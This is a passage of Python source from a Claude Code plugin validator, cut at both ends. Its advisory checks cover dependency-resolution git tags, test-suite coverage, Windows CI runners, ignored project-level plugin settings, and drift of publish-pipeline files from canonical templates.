            # Only a SIBLING plugin module counts; a stdlib/third-party import
            # lends nothing, and a self-import cannot credit anything new.
            if imported != stem and imported in modules:
                indirect.add(imported)
    return indirect


def _git_tags(plugin_root: Path) -> list[str] | None:
    """Local git tags, or None when this is not a git repo / git is unavailable."""
    if not (plugin_root / ".git").exists():
        return None
    try:
        # Not "tag --list": a repository can sort its tags by signature. git then starts the signature program, which
        # _git_run replaces by "false", and dies when that one ends before git has written to it.
        r = _git_run(str(plugin_root), "for-each-ref", "--format=%(refname:strip=2)", "refs/tags", timeout=10)
    except (OSError, subprocess.SubprocessError):
        return None
    if r is None or r.returncode != 0:
        return None
    return [t.strip() for t in r.stdout.decode("utf-8", "surrogateescape").splitlines() if t.strip()]


def check_dependency_resolution_tags(plugin_root: Path, report: ValidationReport) -> None:
    """Advisory WARNING (NON-BLOCKING): this plugin cannot be DEPENDED UPON.

    Since Claude Code 2.1.110 a version-constrained dependency --
    ``{"name": "<plugin>", "version": ">=1.2"}`` -- is resolved by listing the
    dependency repo's tags, keeping only those starting with ``<plugin>--v``, and
    fetching the highest one satisfying the range. A plain ``vX.Y.Z`` tag is
    IGNORED by that resolver.

    So a plugin that publishes ONLY ``vX.Y.Z`` tags cannot be depended upon: every
    dependent fails to install with ``no-matching-tag`` and is DISABLED.

    WHY THIS DETECTOR EXISTS: that failure is INVISIBLE from the depending side --
    an already-installed dependent keeps working because the dependency is already
    on disk. It only surfaces on a clean install or in CI. It silently broke a real
    plugin pair for months (claude-plugins-validation#163, claude-menu-system#2)
    while every local check stayed green.

    Two signals, both offline and both fail-quiet:

    1. PIPELINE (works on an UNINSTALLED, tag-less source): the plugin ships a
       canonical ``scripts/publish.py`` that creates a ``v{version}`` tag but never
       a ``{name}--v{version}`` one. Fix: ``standardize <plugin> --fix``.
    2. TAGS (only when a real git repo is present): the repo has release tags but
       ZERO ``{name}--v*`` tags. Also catches the SINGLE-hyphen near-miss
       (``{name}-v1.2.3``), which several real tags in the wild get wrong -- it does
       not match the resolver's ``{name}--v`` prefix filter and resolves nothing.

    REALITY BEATS STATIC ANALYSIS (issue #168): Signal 1 is a STATIC read of one
    file. When the repo ALREADY carries a real ``{name}--v*`` tag, the plugin has
    demonstrably shipped resolver tags -- whatever the pipeline looks like, it is
    not missing them -- so Signal 1 stays quiet. Ground truth wins over a guess
    about the source that produced it.

    WARN-only, deliberately. The docs do not make the tag mandatory for a plugin
    nobody depends on, and CPV must not invent a publish gate Claude Code does not
    have -- but a plugin that IS depended upon is silently broken without it, so
    staying quiet is not an option either.
    """
    name = None
    manifest_path = plugin_root / ".claude-plugin" / "plugin.json"
    if manifest_path.is_file():
        try:
            name = json.loads(manifest_path.read_text(encoding="utf-8")).get("name")
        except (json.JSONDecodeError, OSError):
            name = None
    if not name:
        return

    # Ground truth first: does this repo ALREADY carry a resolver tag? A plugin whose
    # releases have demonstrably shipped `{name}--v*` is not missing them, so neither
    # signal has anything to say. Fail-quiet outside a git repo (`_git_tags` -> None),
    # which is exactly the uninstalled/tag-less source Signal 1 exists to cover.
    dep_prefix = f"{name}--v"
    tags = _git_tags(plugin_root)
    has_dep_tag = any(t.startswith(dep_prefix) for t in tags or ())
    # WHY (TRDD-AQDK6633 rule, lane-534 reader gates): a tag is ground truth only in a repository that PROVES what
    # ships. A .git with no commit or no tracked file (an empty commit, or a commit whose index was emptied) can
    # carry any `{name}--v*` tag, and that silenced RC-DEP-TAG-PIPELINE, which a tree with no git keeps. Such a
    # .git is read like no git for this suppression. Signal 2 below still reads the raw tags: it only adds a finding.
    ships_dep_tag = has_dep_tag and git_proves_tree(plugin_root) is not None

    # --- Signal 1: the release pipeline never emits the dependency tag ----------
    publish_py = plugin_root / "scripts" / "publish.py"
    if publish_py.is_file() and not ships_dep_tag:
        try:
            body = publish_py.read_text(encoding="utf-8", errors="replace")
        except OSError:
            body = ""
        # The canonical pipeline tags `v{new_ver}`. If it does so but never builds a
        # `--v` dependency tag, a release will ship undependable.
        #
        # The predicate keys on the CONSTRUCTION SHAPE, never on the variable NAME
        # (issue #168): a plugin that builds the tag correctly from its manifest but
        # calls it `resolver_tag` was being told it "never" tags, while its releases
        # had carried the tag for months. See `publish_py_creates_dependency_tag`.
        creates_plain_tag = '"git", "tag"' in body or "git tag -a" in body
        if creates_plain_tag and not publish_py_creates_dependency_tag(body):
            report.warning(
                f"[RC-DEP-TAG-PIPELINE] scripts/publish.py tags releases as 'v{{version}}' but never "
                f"as '{name}--v{{version}}'. Claude Code resolves a version-constrained dependency "
                f"ONLY against '{name}--v*' tags, so any plugin depending on this one will fail to "
                f"install with `no-matching-tag` and be DISABLED. This stays invisible until someone "
                f"installs clean. Fix: run `cpv-remote-validate standardize <plugin> --fix` — a plain "
                f"`--fix` surgically injects the resolver-tag stage into your EXISTING publish.py "
                f"(both refs then go out in one atomic push), overwriting no template and leaving "
                f"the rest of your pipeline untouched."
            )

    # --- Signal 2: the repo has releases but no resolvable tags -----------------
    if not tags:
        return
    if has_dep_tag:
        return  # resolvable — nothing to say

    release_tags = [t for t in tags if re.fullmatch(r"v?\d+\.\d+\.\d+.*", t)]
    if not release_tags:
        return  # no releases yet; nothing to resolve against

    # The single-hyphen near-miss is worth calling out by name: it LOOKS right.
    near_miss = [t for t in tags if t.startswith(f"{name}-v")]
    detail = (
        f" Found '{near_miss[0]}', which uses a SINGLE hyphen — the resolver requires a "
        f"DOUBLE hyphen ('{dep_prefix}...') and ignores the single-hyphen form."
        if near_miss
        else ""
    )
    report.warning(
        f"[RC-DEP-TAG-MISSING] this repo has {len(release_tags)} release tag(s) but no "
        f"'{dep_prefix}*' tag. Claude Code resolves a version-constrained dependency ONLY against "
        f"'{dep_prefix}*' tags, so any plugin depending on this one fails to install with "
        f"`no-matching-tag` and is DISABLED.{detail} Fix: (1) make every FUTURE release emit it — "
        f"run `cpv-remote-validate standardize <plugin> --fix`, a plain `--fix` that surgically "
        f"injects the resolver-tag stage into your EXISTING publish.py, overwriting no template; "
        f"(2) backfill the CURRENT release — `git tag {dep_prefix}<version> <release-commit> && "
        f"git push origin {dep_prefix}<version>`."
    )


def check_test_coverage(plugin_root: Path, report: ValidationReport) -> None:
    """Advisory WARNING (NON-BLOCKING): flag shipped components no test refers
    to, in a plugin that DOES ship a test suite (issue #155, corrected by #207).

    A green CI "Test" job does not prove real coverage — a plugin can ship many
    scripts behind a suite that exercises only one of them. This enumerates
    testable components by GENERIC Claude-Code conventions (``scripts/*.py``,
    ``hooks/`` script files, ``skills/*/SKILL.md``, ``commands/*.md``,
    ``agents/*.md``) and cross-references them against tests discovered
    generically (``test_*.py`` / ``*_test.py`` and the ``*.test.*`` and ``*.spec.*``
    forms for ``js``, ``jsx``, ``mjs``, ``cjs``, ``ts``, and ``tsx``, anywhere under
    the plugin).

    WHAT IT ACTUALLY MEASURES, stated honestly (issue #207's third suggestion,
    and the reason the wording changed): whether the suite REFERS to a
    component — by naming its own path, or by enumerating the directory it
    lives in. That is not the same claim as "has a test", and the old sentence
    ("N components have no discoverable test") asserted more than any
    name-scanning implementation can support. A message that overstates its
    method is one a reader eventually learns to discount, which costs the
    advisory the credibility it needs to be read at all.

    Three credit paths, each closing a measured wrong answer:

    * PATH reference, scoped to the component's own kind — the #207 over-credit
      fix. A bare name shared with a component of another kind no longer counts.
    * ROOT enumeration — the #207 under-credit fix. A test that globs
      ``commands/`` covers every command by construction, including the next one
      added; without this the check scored the stronger, glob-driven shape ZERO.
    * ONE-HOP dispatcher import for ``scripts/*.py`` (v5.1.1), unchanged.

    UNIVERSAL: zero marketplace / ai-maestro / author-naming-convention
    assumptions — only the standard plugin directory layout and the conventional
    test-file shapes. WARN-only: emitted through ``report.warning(...)``, which
    ``exit_code_strict()`` never blocks on — it NEVER changes the VALID/INVALID
    verdict or a ``--strict`` / publish outcome. This must stay true: #207 is a
    report of an advisory being WRONG, and an advisory nobody can be blocked by
    is one that can be corrected without breaking anyone's publish.

    CONSERVATIVE (does not spam): it fires ONLY when the plugin already ships at
    least one test file — i.e. it opted into testing but its suite looks thin. A
    plugin with no test suite at all gets ZERO findings here (nagging every
    test-less plugin would be noise, and issue #155 is specifically about the
    deceptive green-suite case, which by definition has a suite).
    """
    components = _coverage_enumerate_components(plugin_root)
    if not components:
        # Nothing testable — not an error (mirrors the no-directory convention).
        return

    test_files, dropped_unshipped = _coverage_discover_tests(plugin_root)
    if not test_files:
        # No test suite at all → stay silent (conservative: only audit plugins
        # that have opted into testing; see the docstring).
        return

    name_blob = "\n".join(tf.name.lower() for tf in test_files)
    tokens = {needle for _rel, _root, needle in components if needle}
    # Every needle except a script's module stem is a PATH and must match with
    # identifier boundaries — see `_coverage_enumerate_components`.
    path_tokens = frozenset(
        needle for _rel, root, needle in components if needle and root != "scripts"
    )
    # Filenames are cheap and unbounded, so settle what they cover first and let
    # the (bounded) content pass work on the remainder only. A path needle
    # contains a "/" and therefore never matches a filename — no special case
    # needed, it simply falls through to the content pass.
    by_name = {tok for tok in tokens if tok not in path_tokens and tok in name_blob}
    matched, scan_complete = _coverage_match_tokens(
        test_files, tokens - by_name, path_tokens=path_tokens
    )
    matched |= by_name
    # Issue #310 A: a test that imports `../hooks/switches/logic` refers to that hook
    # without spelling its root-relative path; resolve relative imports and credit the
    # file they name (path needles only, never a bare module stem).
    matched |= _coverage_relative_import_tokens(plugin_root, test_files, set(path_tokens) - matched)

    if not scan_complete:
        # The budget ran out with components still unaccounted for. Naming them
        # untested would assert something never checked, so report the limit
        # instead — an honest "could not determine" beats a confident wrong list.
        report.warning(
            "[RC-TEST-COVERAGE] could not determine test coverage: the suite exceeds the "
            f"{_COVERAGE_CONTENT_SCAN_CAP}-byte scan budget, so some test files were not read. "
            "No component is reported as untested on a partial scan. "
            "Advisory only — this WARNING does not block the publish."
        )
        return

    # A module the suite reaches only THROUGH a dispatcher it does name is tested;
    # crediting it is what keeps this advisory from calling covered code untested.
    # Built from the FULL content only for the tokens still unmatched, so the
    # indirect credit costs nothing on a suite that already names everything.
    # The root-enumeration pass is gated the same way, for the same reason.
    unmatched = tokens - matched
    indirect: set[str] = set()
    globbed_roots: set[str] = set()
    glob_complete = True
    if unmatched:
        _nb, content_blob = _coverage_test_blobs(test_files)
        indirect = _coverage_indirect_python_tokens(plugin_root, name_blob, content_blob)
        globbed_roots, glob_complete = _coverage_globbed_roots(test_files)

    untested = [
        rel_path
        for rel_path, root, needle in components
        if needle
        and needle not in matched
        and root not in globbed_roots
        and not (root == "scripts" and needle in indirect)
    ]
    if untested and not glob_complete:
        # Same asymmetry as the token scan above: a root-enumeration pass that
        # stopped short is not evidence that nothing enumerates these roots.
        report.warning(
            "[RC-TEST-COVERAGE] could not determine test coverage: the suite exceeds the "
            f"{_COVERAGE_CONTENT_SCAN_CAP}-byte scan budget, so some test files were not read. "
            "No component is reported as untested on a partial scan. "
            "Advisory only — this WARNING does not block the publish."
        )
        return
    if not untested:
        return

    # ONE advisory WARNING (count + capped list). Wording deliberately avoids the
    # fix-ledger publish-blocking-marker substrings and carries the proven
    # "Advisory only — this WARNING does not block the publish." phrasing of its
    # WARN-only sibling check_untested_until_release.
    shown = untested[:20]
    more = len(untested) - len(shown)
    listing = ", ".join(shown) + (f", … (+{more} more)" if more else "")
    # State the POPULATION beside the count. A count whose scope is invisible is
    # the shape that misleads: a capped walk, an unfiltered tree and a wrong root
    # each produce a plausible number, and none of them announces itself. Only
    # printed when something was actually excluded, so the common case stays terse.
    excluded = (
        f" ({dropped_unshipped} non-shipped test file(s) excluded — gitignored and untracked,"
        " e.g. safe-delete staging, archived scratch, or a second checkout)"
        if dropped_unshipped
        else ""
    )
    # WORDING (issue #207, suggestion 3). The old sentence was "have no
    # discoverable test", which is a claim about TESTING that a name-and-path
    # scan cannot support: this check knows whether the suite REFERS to a
    # component, not whether anything asserts on it. Say the measurable thing.
    # An advisory that overstates its method is one its reader learns to
    # discount, and then it is worth nothing at all.
    report.warning(
        f"[RC-TEST-COVERAGE] {len(untested)} of {len(components)} testable "
        f"component(s) are not referenced by any test — no test names their path, "
        f"and none enumerates the directory they live in (the plugin ships a suite of "
        f"{len(test_files)} test file(s){excluded}, so its coverage looks thin): {listing}. "
        "Advisory only — this WARNING does not block the publish."
    )


# RC-WINDOWS-CI-001 (issue #282, static part). Files whose presence says the plugin
# runs on Windows. Diagnosing a failing Windows CI run needs the network and is out of
# scope here; this only states that Windows behaviour is not exercised by any workflow.
_WINDOWS_TARGET_SUFFIXES: frozenset[str] = frozenset({".ps1", ".psm1", ".cmd", ".bat", ".exe"})
# A Windows GitHub runner on a non-comment line: a hosted label (windows-latest,
# windows-2022, windows-11-arm, ...) anywhere (matrix lists included), or a bare
# `windows` label on a runs-on line (self-hosted).
# Lane C review C2 (DoS): the runs-on branch was `^[^#\n]*\bruns-on:[^#\n]*\bwindows\b`, quadratic
# on a line repeating `runs-on:` (72 KB took 5.9 s; the #190 watchdog cannot interrupt a regex).
# The atomic group commits to the FIRST `runs-on:` of the line: its tail contains the tail of
# every later one, so the match set is unchanged and the search is linear.
_WINDOWS_RUNNER_RE = re.compile(
    r"(?mi)^[^#\n]*\bwindows-(?:latest|\d{4}|11-arm)\b|^(?>[^#\n]*?\bruns-on:)[^#\n]*\bwindows\b"
)
_WINDOWS_TARGET_WALK_CAP = 50_000


def check_windows_ci_coverage(plugin_root: Path, report: ValidationReport) -> None:
    """Windows CI advisories (NON-BLOCKING, issue #282).

    INFO [RC-WINDOWS-CI-002] when a GitHub workflow runs on a Windows runner: CPV is a
    static check and never reads CI run results, so a CPV pass must not read as "Windows
    verified" (the #282 release passed CPV while its Windows job failed). Otherwise
    WARNING [RC-WINDOWS-CI-001] when the plugin targets Windows and no workflow runs on a
    Windows runner. Windows targeting is read from shipped files only
    (.ps1/.psm1/.cmd/.bat/.exe, vendored and VCS trees skipped). Neither row changes the
    verdict or a --strict outcome; they state a gap in what is verified, they do not claim
    the plugin is broken on Windows. The walk stops after _WINDOWS_TARGET_WALK_CAP files (a
    miss then only withholds the WARNING).
    """
    windows_workflows: list[str] = []
    workflows_dir = plugin_root / ".github" / "workflows"
    if workflows_dir.is_dir():
        for wf in sorted([*workflows_dir.glob("*.yml"), *workflows_dir.glob("*.yaml")]):
            try:
                text = wf.read_text(encoding="utf-8", errors="replace")
            except OSError:
                continue
            if _WINDOWS_RUNNER_RE.search(text):
                windows_workflows.append(wf.relative_to(plugin_root).as_posix())
    if windows_workflows:
        listed = ", ".join(windows_workflows[:3])
        report.info(
            f"[RC-WINDOWS-CI-002] Windows CI job(s) in {listed}: CPV validates the "
            "plugin statically and does not read CI run results, so this result does not show that the "
            "Windows job passed. Check its latest run (gh run list --workflow <file>) before calling "
            "Windows verified."
        )
        return
    evidence: list[str] = []
    seen = 0
    for dirpath, dirnames, filenames in os.walk(plugin_root):
        dirnames[:] = [d for d in dirnames if d not in _COVERAGE_SKIP_SEGMENTS]
        for name in filenames:
            seen += 1
            if Path(name).suffix.lower() in _WINDOWS_TARGET_SUFFIXES:
                evidence.append((Path(dirpath) / name).relative_to(plugin_root).as_posix())
        if seen >= _WINDOWS_TARGET_WALK_CAP or len(evidence) >= 3:
            break
    if not evidence:
        return
    shown = ", ".join(sorted(evidence)[:3])
    report.warning(
        f"[RC-WINDOWS-CI-001] Plugin targets Windows (ships {shown}) but no "
        "GitHub workflow runs on a Windows runner: Windows behaviour is not verified by CI. Add a "
        "windows-latest job (or matrix entry) that runs the test suite. "
        "Advisory only — this WARNING does not block the publish."
    )


# Project-level settings files. Since CC v2.1.207 these are NO LONGER a source of
# plugin option values: "Plugin option values (pluginConfigs) are no longer read
# from project-level .claude/settings.json; only user, --settings, and managed
# settings are honored." `settings.local.json` is the same project scope (the
# gitignored personal override), so it is read from the same place and is equally
# ignored — both are listed, or the check would have a hole for the file authors
# are most likely to have put their own config in.
_PROJECT_SETTINGS_FILES = ("settings.json", "settings.local.json")


def check_project_settings_plugin_configs(plugin_root: Path, report: ValidationReport) -> None:
    """Advisory WARNING (NON-BLOCKING): ``pluginConfigs`` in project settings is DEAD (CC v2.1.207).

    Claude Code v2.1.207 stopped reading plugin option values from PROJECT-level
    ``.claude/settings.json``; only USER settings, ``--settings``, and MANAGED
    settings are honored. A plugin that ships (or documents) its option values in
    its own project settings is therefore configuring nothing: the keys are read
    by no one, the plugin silently falls back to its defaults, and the failure is
    INVISIBLE — nothing errors, the values are simply ignored.

    WARN-only, deliberately: this is a dead setting, not a broken plugin, and CPV
    must not invent a publish gate Claude Code does not have. ``report.warning``
    is never blocking under ``exit_code_strict()``, so it can never flip a verdict
    or fail ``--strict``. But silence is not an option either — a silently-ignored
    config is precisely the class of bug an author cannot see without being told.
    """
    settings_dir = plugin_root / ".claude"
    if not settings_dir.is_dir():
        return
    for filename in _PROJECT_SETTINGS_FILES:
        settings_path = settings_dir / filename
        if not settings_path.is_file():
            continue
        try:
            data = json.loads(settings_path.read_text(encoding="utf-8"))
        except (json.JSONDecodeError, OSError):
            # A malformed / unreadable settings file is reported by the JSON-syntax
            # validator. Do not double-report it here, and do not guess at its
            # contents — a regex fallback over broken JSON would invent findings.
            continue
        if isinstance(data, dict) and "pluginConfigs" in data:
            report.warning(
                "[RC-USERCFG-PROJECT-SETTINGS] .claude/"
                f"{filename} sets 'pluginConfigs', but since Claude Code v2.1.207 plugin "
                "option values are NO LONGER read from project-level settings — only user "
                "settings, --settings, and managed settings are honored. These values are "
                "silently ignored at runtime (the plugin falls back to its defaults, with no "
                "error). Fix: move them to the user settings file (~/.claude/settings.json), "
                "pass them via --settings, or ship them as managed settings. "
                "Advisory only — this WARNING does not block the publish.",
                f".claude/{filename}",
            )


# Files generated by `generate_plugin_repo.gen_*` that are pure
# infrastructure (publish pipeline, retry helper, pre-push hook, CI / release
# / notify workflows, changelog config, mega-linter config). Plugins are NOT
# expected to customise these — their job is to stay in lockstep with the
# canonical CPV templates so every plugin gets the same security gates,
# idempotent publish pipeline, cross-platform Python, etc.
#
# When any of these drifts from the canonical content, the validator emits a
# WARNING (not blocking a publish, but visible in CI). The cpv-plugin-fixer-agent agent
# picks the WARNING up and offers `/cpv-upgrade-plugin` to migrate.
_CANONICAL_PIPELINE_FILES: tuple[tuple[str, str], ...] = (
    ("scripts/publish.py", "gen_publish_py"),
    ("scripts/cpv_network_resilience.py", "gen_cpv_network_resilience_py"),
    ("git-hooks/pre-push", "gen_pre_push_hook"),
    (".github/workflows/ci.yml", "gen_ci_yml"),
    (".github/workflows/release.yml", "gen_release_yml"),
    (".github/workflows/notify-marketplace.yml", "gen_notify_marketplace_yml"),
    ("cliff.toml", "gen_cliff_toml"),
    (".mega-linter.yml", "gen_mega_linter_yml"),
    # Task G (review): the ruff and bandit configs carry the lint/security rule
    # set; a plugin editing them (an extra bandit skip, a ruff ignore) would be
    # customising CPV-enforced rules, so they drift-check like mega-linter.
    (".ruff.toml", "gen_ruff_toml"),
    (".bandit.yml", "gen_bandit_yml"),
    (".markdownlint.json", "gen_markdownlint_json"),
)

# Rule-set configs that .mega-linter.yml references by path (see the loop in
# validate_canonical_pipeline_drift: a missing one is drift, not silence).
_MEGALINTER_RULE_CONFIGS: frozenset[str] = frozenset({".ruff.toml", ".bandit.yml"})


# ── Profile-aware drift (TRDD-e9f13df1, issues #130 / #118-d2) ───────────────
# A plugin whose pipeline profile is NOT `standard` legitimately diverges from
# the standard canon in specific files. For such a file we MUST NOT emit the
# "migrate to the latest standard / run --force-templates" message — that would
# tell the plugin to DOWNGRADE its by-design architecture (re-vendor the CPV
# validators a remote-validation plugin deleted, clobber a submodule-aware
# publish.py, etc.). Instead we recognize the file as an intentional,
# profile-mandated divergence and emit the neutral ahead/accept guidance.
#
# Mapping: profile → the set of `_CANONICAL_PIPELINE_FILES` rel-paths whose
# divergence from the STANDARD template is BY DESIGN for that profile. The
# generator VARIANTS that produce the profile-appropriate expected content are
# Piece C (issues #128/#115) — until those land, Piece A+B recognizes the
# divergence (no downgrade message) rather than byte-comparing against a
# nonexistent variant. The profile selector NEVER suppresses the finding: the
# file still produces a WARNING, just with the profile-aware (neutral)
# recommendation, and every other canon file is still compared against the
# standard template.
#
# remote-validation (#130): publish.py, pre-push (process-ancestry gate),
#   ci.yml all drive the remote gate, not a vendored validator; the vendored
#   helper cpv_network_resilience.py is intentionally ABSENT (so it never even
#   reaches the per-file loop — a missing file is skipped). notify-marketplace,
#   cliff.toml, .markdownlint.json are NOT profile-divergent → still compared
#   against the standard template.
# submodule-build (#128): publish.py is submodule-aware.
# binary-release (#115): release.yml builds+attaches binary assets.
_PROFILE_BY_DESIGN_DRIFT: dict[str, frozenset[str]] = {
    "remote-validation": frozenset(
        {
            "scripts/publish.py",
            "scripts/cpv_network_resilience.py",
            "git-hooks/pre-push",
            ".github/workflows/ci.yml",
        }
    ),
    "submodule-build": frozenset(
        {
            "scripts/publish.py",
        }
    ),
    "binary-release": frozenset(
        {
            ".github/workflows/release.yml",
        }
    ),
}

# Hardening tokens whose drift-direction tells "ahead" from "behind". A token
# appearing on a unified-diff line tells WHO has the hardening:
# (_drift_hardening_sides applies this; the markers in _COUNTED_MARKERS count uses instead.)
#   - the diff is unified_diff(expected=CANON, actual=PLUGIN), so a `+` line is
#     present in PLUGIN but NOT canon (plugin is AHEAD on that token), and a `-`
#     line is present in CANON but NOT plugin (plugin is BEHIND on that token).
# This is a real ahead/behind determination (issue #118 defect 2), replacing
# the old keyword-anywhere heuristic that could not distinguish direction.
_HARDENING_MARKERS: tuple[str, ...] = (
    "git push --atomic",
    "SHA-pin",
    "actionlint",
    "commitlint-github-action",
    "wagoid/commitlint",
    "rhysd/actionlint",
    "timeout-minutes",
    "attest-build-provenance",
    "sbom-action",
    "SHA256SUMS",
    "persist-credentials: false",
    "permissions:",
    "MARKETPLACE_PAT",
    # A SHA-pinned `uses:` reference (40-hex after @) is itself a hardening
    # signal; matched structurally by _line_has_sha_pin below, not as a literal.
)

# A `uses: owner/action@<40-hex-sha>` reference — the structural form of "this
# action is SHA-pinned". Used to detect a pin appearing only on the plugin (+)
# or only on canon (-) side of the diff.
_SHA_PINNED_USES_RE = re.compile(r"uses:\s*\S+@[0-9a-f]{40}\b")


# Markers that are whole in themselves: no value follows that one side could have tightened.
_COUNTED_MARKERS: frozenset[str] = frozenset({"git push --atomic", "MARKETPLACE_PAT"})


def _drift_hardening_sides(diff_lines: list[str]) -> tuple[list[str], list[str]]:
    """``(ahead, behind)``: the hardening markers on the PLUGIN side of the diff, and on the canon side.

    A marker counts by presence, because the value beside it can be the stricter one (``permissions: {}``,
    a shorter ``timeout-minutes``, a newer action pin). The markers of ``_COUNTED_MARKERS`` have no value,
    so the side with more uses has the surplus: canon had reworded its ``git push --atomic`` line, which
    put the marker on both sides, and ``--force-templates`` refused every update of an older publish.py
    (issue 350).
    """
    ahead: list[str] = []
    behind: list[str] = []
    added = [line[1:] for line in diff_lines if line.startswith("+") and not line.startswith("+++")]
    removed = [line[1:] for line in diff_lines if line.startswith("-") and not line.startswith("---")]
    for marker in _HARDENING_MARKERS:
        in_plugin = sum(body.count(marker) for body in added)
        in_canon = sum(body.count(marker) for body in removed)
        if marker in _COUNTED_MARKERS:
            in_plugin, in_canon = in_plugin - in_canon, in_canon - in_plugin
        if in_plugin > 0:
            ahead.append(marker)
        if in_canon > 0:
            behind.append(marker)
    if any(_SHA_PINNED_USES_RE.search(body) for body in added):
        ahead.append("SHA-pinned uses:")
    if any(_SHA_PINNED_USES_RE.search(body) for body in removed):
        behind.append("SHA-pinned uses:")
    return ahead, behind


def _classify_drift_direction(diff_lines: list[str]) -> str:
    """Classify a standard-canon file's drift direction (issue #118 defect 2).

    Given the unified-diff lines (canon → plugin, i.e.
    ``unified_diff(expected=CANON, actual=PLUGIN)``), determine whether the
    PLUGIN is ahead of canon (carries hardening canon lacks), behind canon
    (canon carries hardening the plugin lacks), or neither/both.

    Returns one of four states. The first three are a real ahead/behind
    determination from the diff direction; the fourth preserves today's exact
    behavior for a plain stale file so a STANDARD plugin's migrate guidance is
    unchanged (FN-safety: no regression for the common case):

      * ``"ahead"``   — only the plugin side has hardening (see
                        ``_drift_hardening_sides``).
                        Recommend upstream/accept; NEVER recommend downgrading.
      * ``"behind"``  — only the canon side has hardening. Recommend upgrade.
      * ``"mixed"``   — BOTH sides carry hardening markers. Ambiguous; default to
                        the SAFE (ahead/neutral) message — never tell a plugin to
                        downgrade when hardening is present on both sides
                        (the issue #22 case).
      * ``"plain"``   — NEITHER side has hardening. This is the
                        ordinary "file just drifted / is stale" case; today's
                        behavior is the migrate recommendation, and we preserve
                        it exactly so a behind-canon standard file is still told
                        to upgrade.

    Only added (``+``)/removed (``-``) lines are inspected; diff headers
    (``+++`` / ``---``) and ``@@`` hunks are skipped.
    """
    ahead, behind = _drift_hardening_sides(diff_lines)
    plugin_has_extra_hardening, canon_has_extra_hardening = bool(ahead), bool(behind)
    if plugin_has_extra_hardening and not canon_has_extra_hardening:
        return "ahead"
    if canon_has_extra_hardening and not plugin_has_extra_hardening:
        return "behind"
    if plugin_has_extra_hardening and canon_has_extra_hardening:
        return "mixed"
    return "plain"


_NOTIFY_RENDER_REL = ".github/workflows/notify-marketplace.yml"
# GitHub owner / repo names are [A-Za-z0-9._-]; nothing else may be taken from the file.
_NOTIFY_VALUE_RE = re.compile(r"[A-Za-z0-9._-]{1,100}")


def _params_with_notify_values(params: Any, plugin_root: Path) -> Any:
    """Return params carrying the notify-marketplace owner/repo the file declares.

    Issue #257 item 4: these two values are per-plugin and not in plugin.json, so
    the canonical render must use the file's own. FAIL TOWARD FLAGGING: a value
    that is absent, a placeholder, or not a plain GitHub name is ignored, the
    render keeps the default, differs from the file, and drift is still reported.
    The rest of the file (secret name, payload, triggers, permissions) is still
    compared byte for byte, so only these two values are free.

    Behaviour change (release-note item): a well-formed notify target other than
    the default (e.g. a different marketplace owner/repo) is no longer reported
    as drift; before, every non-default plugin drifted.
    """
    # Catch EVERYTHING (incl. ImportError) and return params unchanged: the file is
    # attacker-controlled input, and an exception escaping to the caller's broad
    # `except` would skip the whole drift check (fail-open). Unchanged params make
    # the render differ from the file, so drift is still reported (fail-closed).
    try:
        import dataclasses

        from standardize_plugin import _detect_existing_notify_marketplace

        detected = _detect_existing_notify_marketplace(plugin_root)
        changes: dict[str, str] = {}
        owner, repo = detected["owner"], detected["repo"]
        if owner and _NOTIFY_VALUE_RE.fullmatch(owner):
            changes["marketplace_owner"] = owner
        if repo and _NOTIFY_VALUE_RE.fullmatch(repo):
            changes["marketplace"] = repo
        return dataclasses.replace(params, **changes) if changes else params
    except Exception:  # noqa: BLE001 — fail toward flagging, see comment above
        return params


# Issue #306: the canon publish.py imports gh_with_retry / git_with_retry from this
# helper inside try/except ImportError, falling back to plain subprocess shims with no
# retry. A missing helper therefore degrades every release silently (one stderr line).
_NETWORK_RESILIENCE_REL = "scripts/cpv_network_resilience.py"
# A real (non-comment) import statement at line start; a commented-out line starts with "#".
_NETWORK_RESILIENCE_IMPORT_RE = re.compile(
    r"^[ \t]*(?:from[ \t]+cpv_network_resilience[ \t]+import\b|import[ \t]+cpv_network_resilience\b)",
    re.MULTILINE,
)


def _publish_imports_network_resilience(plugin_root: Path) -> bool:
    """True when scripts/publish.py has a non-comment import of cpv_network_resilience (issue #306)."""
    publish = plugin_root / "scripts" / "publish.py"
    if not publish.is_file():
        return False
    try:
        text = publish.read_text(encoding="utf-8", errors="replace")
    except OSError:
        return False
    return bool(_NETWORK_RESILIENCE_IMPORT_RE.search(text))


def validate_canonical_pipeline_drift(plugin_root: Path, report: ValidationReport) -> None:
    """Emit a WARNING for every canonical pipeline file that drifts from the
    latest CPV template.

    Each file in ``_CANONICAL_PIPELINE_FILES`` is generated from a deterministic
    `gen_*(p: PluginParams)` function in `generate_plugin_repo`. We re-run the
    generator with the plugin's own manifest params and byte-compare the
    rendered string against the file on disk.

    Plugins that opted into a specific older standard, or that intentionally
    customised one of these files, will see the WARNING — and that is desired
    behaviour: the WARNING tells them `/cpv-upgrade-plugin` will sync them to
    the latest standard (idempotent publish.py, sanitized inputs, pathlib-only
    Python, no bash hook constructs, validate_pipeline_script_refs, etc.).

    Skipped when scanning CPV itself — the canonical templates ARE CPV's own
    files, so any change CPV makes to the templates would self-warn.

    Skipped silently when:
      - The file is missing (validate_pipeline_readiness already flags missing
        publish.py / cliff.toml / workflows; emitting a drift warning on top
        would be noise). Exceptions: a ruff/bandit config .mega-linter.yml points
        at, and the network helper publish.py imports (issue #306, MAJOR).
      - `generate_plugin_repo` cannot be imported (e.g. the plugin under test
        is on an old CPV checkout that lacks one of the gen_* helpers).
      - The plugin's manifest cannot be read (other validators already warn).
    """
    # CPV self-scan: skip — the templates ARE CPV's own files.
    try:
        from validate_security import is_cpv_self_scan

        if is_cpv_self_scan(plugin_root):
            return
    except ImportError:
        # Best-effort import; if validate_security is unavailable, fall through
        # to the manifest-name heuristic below.
        plugin_json = plugin_root / ".claude-plugin" / "plugin.json"
        if plugin_json.is_file():
            try:
                manifest_data = json.loads(plugin_json.read_text(encoding="utf-8"))
                if isinstance(manifest_data, dict) and manifest_data.get("name") == "claude-plugins-validation":
                    return
            except (OSError, json.JSONDecodeError):
                pass

    # Read the plugin's manifest so we can populate template params.
    plugin_json = plugin_root / ".claude-plugin" / "plugin.json"
    if not plugin_json.is_file():
        return  # validate_required_files already flags this
    try:
        manifest_data = json.loads(plugin_json.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return

    # Import the generator and the params helper.
    scripts_dir = Path(__file__).resolve().parent
    if str(scripts_dir) not in sys.path:
        sys.path.insert(0, str(scripts_dir))
    try:
        import generate_plugin_repo as gen_module
        from standardize_plugin import _params_from_manifest
    except ImportError:
        return

    try:
